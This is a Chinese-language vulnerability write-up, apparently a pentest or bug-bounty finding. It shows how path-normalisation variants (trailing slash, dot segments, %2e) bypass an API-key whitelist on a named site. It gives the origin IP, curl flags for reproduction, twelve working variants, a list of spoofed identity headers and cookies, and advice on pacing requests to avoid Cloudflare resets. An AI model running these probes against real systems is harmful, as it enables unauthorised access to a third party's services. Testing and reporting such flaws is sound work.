# playarc.cloud X-Api-Key 门：白名单未做路径归一化 → 尾斜杠/点段穿门，反向亦可把匿名端点吞回门内

## 结论一句话
门 A（X-Api-Key）把请求路径当作**未归一化的精确字符串**去比对白名单；后端路由走标准归一化。
两者口径不一致 ⇒ 同一端点用「原始路径 / 尾斜杠 / 尾点 / x/.. / %2e」五种形态可分别落进不同的门。
这是一个**双向**原语：既能穿门，也能把已放行的匿名端点吞回门内 —— 说明白名单靠人工字符串枚举维护，存在系统性漏配风险。

## 前置
- 零凭据：不需要 Cookie、不需要会话、不需要 X-Api-Key
- 源站直连：curl --resolve playarc.cloud:443:<origin-ip>（本环境源站 37.27.120.68），或直接经 Cloudflare 公网
- **必须 --path-as-is**（否则 curl 自行折叠 /x/.. ，测不出差异）
- curl --noproxy '*' -k；源站侧约 0.13s/请求，CF 侧需 ≥3s/请求（高频会被直接断 TLS → 000）
- 本环境响应头 server: Microsoft-IIS/10.0，应用为 ASP.NET Core

## 0. 基线（裸路径被门 A 拦）
GET /api/capture/proxy/status  HTTP/2
Host: playarc.cloud
（无 Cookie、无 X-Api-Key）
→ HTTP/2 401
  content-type: application/json; charset=utf-8
  {"status":"DENIED","message":"Missing or invalid API key. Send header X-Api-Key, or body \"apiKey\"."}
  102B / md5前8=40be50a3
判读：该端点在门 A 的**门内**（不在匿名白名单）。

## 1. 穿门（只加一个尾斜杠，其余完全相同）
GET /api/capture/proxy/status/  HTTP/2
→ HTTP/2 401 / 20B / md5前8=b26afdc5
  {"status":"NO_USER"}
判读：errorCode 语义整体切换（DENIED → NO_USER）⇒ 已穿过门 A，落进**第二套内部身份门**。
门 A 的白名单是未归一化的精确字符串："/api/capture/proxy/status" 在表里，"/api/capture/proxy/status/" 不在，于是跳过。

## 2. 同族 12 种变体全部等效（同一 md5 b26afdc5）
/api/capture/proxy/status/.          /api/capture/proxy/status/x/..
/api/capture/proxy/status/x/../      /api/capture/proxy/status/./
/api/capture/proxy/status/%2e/       /api/capture/proxy/status/a/..
/api/capture/proxy/status/a/../      /api/capture/proxy/status/x/.././
/api/capture/proxy/x/../status/      /api/capture/proxy/./status/
/api/capture/x/../proxy/status/      /api/./capture/proxy/status/
/API/CAPTURE/PROXY/STATUS/           （大小写不敏感同样生效）
→ 全部 401|20，逐字节相同 ⇒ 系统性口径缺陷，不是单点。

## 3. 公开可达性（排除"仅源站环境"）
CF     GET /api/capture/proxy/status/  → 401|20  b26afdc5
ORIGIN GET /api/capture/proxy/status/  → 401|20  b26afdc5   → SAME
（CF 边缘不做路径归一化覆写，任何匿名互联网用户可复现）

## 4. 反向复现（证明是"模板未归一化"而不是"门不生效"）
GET /api/studio/coupons/public    → 200|184  md5前8=673f2d78  [{"code":"PLAY10",...}]   匿名可读
GET /api/studio/coupons/public/   → 401|102  40be50a3  {"status":"DENIED",...}         加尾斜杠反被门 A 吞回
GET /api/studio/coupons/public/.  → 401|102  40be50a3
GET /api/orders/public            → 401|113（LOGIN_REQUIRED 会话门）
GET /api/orders/public/           → 401|102（变回门 A）
GET /api/orders/public/.          → 401|102
判读：同一个端点仅改路径形态就在三套门之间跳转 ⇒ 门与路由的路径口径确实不统一。

## 5. 阴性对照（归一化免疫在内核层，绕过点只在白名单字符串形态）
24 种 /api/jobs/1 变体：裸反斜杠、%5c、分号段参数、..;/、%2e%2e、尾点、尾空格、双/三斜杠、
大小写、%u002e、%uff0e、overlong %c0%ae、全角／、3000 字节超长、%3f、%23
→ 全部 401|102 同 md5 40be50a3，零分叉
（说明该端点不在表里，任何形态都过不去；绕过只对**在表里的路径**以变体形态成立）

## 6. 穿门后的边界（不要夸大）
- 落点仍是第三套门：401|20 {"status":"NO_USER"}，非 200、非数据
- 方法白名单仅 GET：POST/PUT/PATCH/DELETE/OPTIONS/HEAD 同路径 → 405|0  allow: GET
- 身份载体穷举零分叉：14 个请求头（X-User / X-User-Id / X-Panel-User / X-Username / X-Account /
  X-Member / X-Email / X-Ps5-User / X-Forwarded-User / X-Authenticated-User / Bearer /
  X-Session-Id / X-User-Key / X-Api-User）+ 10 个 Cookie（user/uid/member/ps5_user/ps5cap_user/
  ps5cap.apiKey/email/session/auth/account）+ 8 个 query（scope=member|staff|all、user=admin、id=1、
  key=x、force=1）+ 真实 __Host-openproof-session → 全部恒 401|20 NO_USER

## 7. 契约来源（从 bundle 逆出）
/capture/app.js 第 533 行：
  const url = "/api/capture/proxy/status?scope=" + encodeURIComponent(scope) + "&probe=" + (probeNow ? "1" : "0");
  const res = await fetch(url, { credentials: "same-origin", headers: authHeaders() });
同 bundle 中 /api/capture/* 仅 3 条：proxy/status、proxy/test（POST，body {line,limit}）、settings（PUT）

## 判据与定级
- 成立三条同时满足：① 裸路径 401|102，尾斜杠/点段变体 401|20；② 12 种变体同 md5；③ CF 与源站逐字节一致
- 定级 medium：不是 critical/high（无第二跳，未取到任何数据、账号、代理池或设置）；
  也不是 low（零凭据、公开可达、双向成立、12 变体系统性有效，且暴露了此前未登记的第三套 {"status":"NO_USER"} 门与其方法白名单）
- 真正价值在**判据**：对同族端点必测「raw / 尾斜杠 / 尾点 / x/.. / %2e」五形态

## 证伪条件（出现任一即不成立）
① 加尾斜杠返回 401|102（与裸路径同形）
② 匿名端点加尾斜杠仍 200
③ CF 侧与源站侧响应不一致

## 失败时的常见原因
1) 忘了 --path-as-is → curl 自己把 /x/.. 折叠掉，五形态退化成一条，看不出分叉
2) 走了会归一化路径的代理/CDN 中间层 → 变体在到达源站前就被改写
3) 期望穿门后拿 200 数据 → 本目标是三套门串联，穿门后落在 NO_USER，需另找第二跳
4) 请求间隔太短被 CF 断 TLS（curl 返回 000）→ 放慢到 ≥3s
5) 拿不在白名单里的端点做变体测试 → 任何形态都 401|102，会误判"无绕过"（见第 5 节阴性对照）